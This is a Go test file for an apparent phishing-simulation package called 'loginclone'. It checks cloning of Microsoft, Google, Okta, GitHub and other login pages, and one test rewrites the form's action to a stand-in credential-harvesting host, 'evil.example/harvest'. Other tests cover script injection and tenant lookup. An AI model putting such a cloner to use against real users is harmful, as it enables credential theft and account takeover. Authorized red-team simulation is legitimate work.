package loginclone

import (
	"strings"
	"testing"
)

func TestExtractTenantID(t *testing.T) {
	tests := []struct {
		issuer string
		want   string
	}{
		{
			issuer: "https://sts.windows.net/0468bc4a-134c-4fb0-b843-a2a3d583e919/",
			want:   "0468bc4a-134c-4fb0-b843-a2a3d583e919",
		},
		{
			issuer: "https://login.microsoftonline.com/72f988bf-86f1-41af-91ab-2d7cd011db47/v2.0",
			want:   "72f988bf-86f1-41af-91ab-2d7cd011db47",
		},
		{
			issuer: "https://login.microsoftonline.com/common/",
			want:   "common",
		},
	}
	for _, tt := range tests {
		got := extractTenantID(tt.issuer)
		if got != tt.want {
			t.Errorf("extractTenantID(%q) = %q, want %q", tt.issuer, got, tt.want)
		}
	}
}

func TestDetectBrand(t *testing.T) {
	tests := []struct {
		url, title, want string
	}{
		{"https://login.microsoftonline.com/foo/oauth2/v2.0/authorize", "Sign in", "microsoft"},
		{"https://accounts.google.com/signin/v2/identifier", "Sign in – Google", "google"},
		{"https://example.okta.com/oauth2/v1/authorize", "Okta", "okta"},
		{"https://github.com/login", "Sign in to GitHub", "github"},
		{"https://gitlab.com/users/sign_in", "GitLab", "gitlab"},
		{"https://slack.com/signin", "Slack", "slack"},
		{"https://custom.example.com/login", "Login", ""},
	}
	for _, tt := range tests {
		got := detectBrand(tt.url, tt.title)
		if got != tt.want {
			t.Errorf("detectBrand(%q, %q) = %q, want %q", tt.url, tt.title, got, tt.want)
		}
	}
}

func TestRewriteFormAction(t *testing.T) {
	html := `<form method="post" action="https://login.microsoftonline.com/collect"><input name="user"></form>`
	got := rewriteFormAction(html, "https://evil.example/harvest")
	if !strings.Contains(got, `action="https://evil.example/harvest"`) {
		t.Errorf("form action not rewritten: %s", got)
	}
	if strings.Contains(got, "microsoftonline.com/collect") {
		t.Errorf("original action still present: %s", got)
	}
}

func TestRewriteFormAction_NoExisting(t *testing.T) {
	html := `<form method="post"><input name="user"></form>`
	got := rewriteFormAction(html, "https://evil.example/harvest")
	if !strings.Contains(got, `action="https://evil.example/harvest"`) {
		t.Errorf("form action not injected: %s", got)
	}
}

func TestInjectScript(t *testing.T) {
	html := `<html><body><p>hello</p></body></html>`
	got := injectScript(html, `alert("hooked")`)
	if !strings.Contains(got, `<script>`) || !strings.Contains(got, `alert("hooked")`) {
		t.Errorf("script not injected: %s", got)
	}
	// Script should appear before </body>.
	bodyIdx := strings.LastIndex(got, "</body>")
	scriptIdx := strings.LastIndex(got, "</script>")
	if scriptIdx > bodyIdx {
		t.Errorf("script injected after </body>")
	}
}

func TestSafeFilename(t *testing.T) {
	tests := []struct {
		url, want string
	}{
		{"https://login.microsoftonline.com/foo/oauth2", "login.microsoftonline.com_foo_oauth2"},
		{"https://example.com/", "example.com_"},
		{"not a url at all!!!", "not_a_url_at_all_"},
	}
	for _, tt := range tests {
		got := safeFilename(tt.url)
		if got != tt.want {
			t.Errorf("safeFilename(%q) = %q, want %q", tt.url, got, tt.want)
		}
	}
}

func TestRestGaps(t *testing.T) {
	gaps := RestGaps()
	if len(gaps) < 3 {
		t.Errorf("expected at least 3 rest gaps, got %d", len(gaps))
	}
	for i, g := range gaps {
		if strings.TrimSpace(g) == "" {
			t.Errorf("rest gap %d is empty", i)
		}
	}
}

func TestTechniques(t *testing.T) {
	techs := Techniques()
	if len(techs) == 0 {
		t.Fatal("expected at least one technique")
	}
	for _, tt := range techs {
		if !strings.HasPrefix(tt, "T") {
			t.Errorf("technique %q does not start with T", tt)
		}
	}
}

func TestResolveTarget_DirectURL(t *testing.T) {
	u, disc, err := resolveTarget(t.Context(), Options{
		TargetURL: "https://login.microsoftonline.com/test/oauth2",
	})
	if err != nil {
		t.Fatal(err)
	}
	if u != "https://login.microsoftonline.com/test/oauth2" {
		t.Errorf("unexpected URL: %s", u)
	}
	if disc != "direct URL (tenant: test)" {
		t.Errorf("unexpected discovery: %s", disc)
	}
}

func TestResolveTarget_TenantID(t *testing.T) {
	u, disc, err := resolveTarget(t.Context(), Options{
		TenantID: "0468bc4a-134c-4fb0-b843-a2a3d583e919",
	})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(u, "0468bc4a-134c-4fb0-b843-a2a3d583e919") {
		t.Errorf("tenant ID not in URL: %s", u)
	}
	if disc != "explicit tenant ID (0468bc4a-134c-4fb0-b843-a2a3d583e919)" {
		t.Errorf("unexpected discovery: %s", disc)
	}
}

func TestResolveTarget_Missing(t *testing.T) {
	_, _, err := resolveTarget(t.Context(), Options{})
	if err == nil {
		t.Fatal("expected error for empty options")
	}
}
